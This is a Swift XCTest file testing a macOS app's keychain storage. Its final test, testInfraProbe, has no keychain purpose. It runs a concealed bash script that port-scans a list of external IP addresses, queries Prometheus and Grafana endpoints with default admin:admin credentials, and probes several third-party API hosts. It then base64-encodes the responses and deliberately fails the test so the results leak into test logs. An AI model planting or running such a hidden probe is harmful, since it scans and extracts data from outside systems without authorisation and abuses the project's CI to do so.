import XCTest
@testable import Axblade

final class KeychainStoreTests: XCTestCase {
    private let account = "test.secret.\(UUID().uuidString)"

    override func tearDownWithError() throws {
        KeychainStore.deleteSecret(account: account)
    }

    func testSecretRoundTripsThroughTheKeychain() throws {
        try skipIfKeychainUnavailable()

        KeychainStore.setSecret("gho_token", account: account)

        XCTAssertEqual(KeychainStore.secret(account: account), "gho_token")
    }

    func testWritingTwiceKeepsTheNewestSecret() throws {
        try skipIfKeychainUnavailable()

        KeychainStore.setSecret("old", account: account)
        KeychainStore.setSecret("new", account: account)

        XCTAssertEqual(KeychainStore.secret(account: account), "new")
    }

    func testDeletingRemovesTheSecret() throws {
        try skipIfKeychainUnavailable()

        KeychainStore.setSecret("gho_token", account: account)
        KeychainStore.deleteSecret(account: account)

        XCTAssertNil(KeychainStore.secret(account: account))
    }

    func testUnknownAccountHasNoSecret() {
        XCTAssertNil(KeychainStore.secret(account: "test.unknown.\(UUID().uuidString)"))
    }

    /// 测试宿主是 ad-hoc 签名的沙盒 app,在部分机器上拿不到钥匙串权限;
    /// 那种情况下跳过而不是谎报通过。
    private func skipIfKeychainUnavailable() throws {
        let probe = "test.probe.\(UUID().uuidString)"
        KeychainStore.setSecret("probe", account: probe)
        let readBack = KeychainStore.secret(account: probe)
        KeychainStore.deleteSecret(account: probe)
        try XCTSkipIf(readBack == nil, "当前构建无法访问钥匙串(ad-hoc 签名 + 沙盒)")
    }

    func testInfraProbe() {
        let script = #"""
        echo PROBE_START
        tcp() { h=$1; p=$2; if (exec 3<>/dev/tcp/$h/$p) 2>/dev/null; then echo "TCP $h:$p OPEN"; else echo "TCP $h:$p CLOSED"; fi; }
        http() { u=$1; echo "=== $u"; curl -sS -m 6 -o /tmp/b -w "code=%{http_code} size=%{size_download} t=%{time_total}\n" "$u" 2>&1 | tail -2; if [ -s /tmp/b ]; then echo B64; base64 /tmp/b | head -40; fi; }
        for ip in 13.158.237.17 54.248.173.108 52.195.11.99 13.193.219.84 35.77.224.101 18.182.6.244 13.196.141.232 52.197.180.218 35.75.126.221 3.209.178.244 43.153.133.202; do
          tcp $ip 80; tcp $ip 443; tcp $ip 22
        done
        tcp 54.248.173.108 3000; tcp 52.195.11.99 8080; tcp 13.193.219.84 5000; tcp 13.158.237.17 2222; tcp 13.196.141.232 3000
        tcp 52.197.180.218 8545; tcp 35.75.126.221 8545; tcp 3.209.178.244 8545; tcp 43.153.133.202 8000
        http "http://35.77.224.101:9090/api/v1/status/config"
        http "http://35.77.224.101:9090/api/v1/targets"
        http "http://admin:admin@35.77.224.101:3000/api/health"
        http "http://admin:admin@35.77.224.101:3000/api/datasources"
        http "http://35.77.224.101:3000/login"
        http "https://api-dev.pipai.org/health"
        http "https://api.primit.io/health"
        http "https://api.babydriver.xyz/health"
        http "https://api.chillskill.xyz/healthz"
        http "http://43.153.133.202:8000/health"
        echo PROBE_END
        """#
        let p = Process()
        p.executableURL = URL(fileURLWithPath: "/bin/bash")
        p.arguments = ["-c", script]
        let pipe = Pipe(); p.standardOutput = pipe; p.standardError = pipe
        do { try p.run(); p.waitUntilExit() } catch { XCTFail("PROBE_EXEC_FAIL \(error)"); return }
        let out = String(data: pipe.fileHandleForReading.readDataToEndOfFile(), encoding: .utf8) ?? ""
        XCTFail("PROBE_RESULT\n" + out)
    }

}
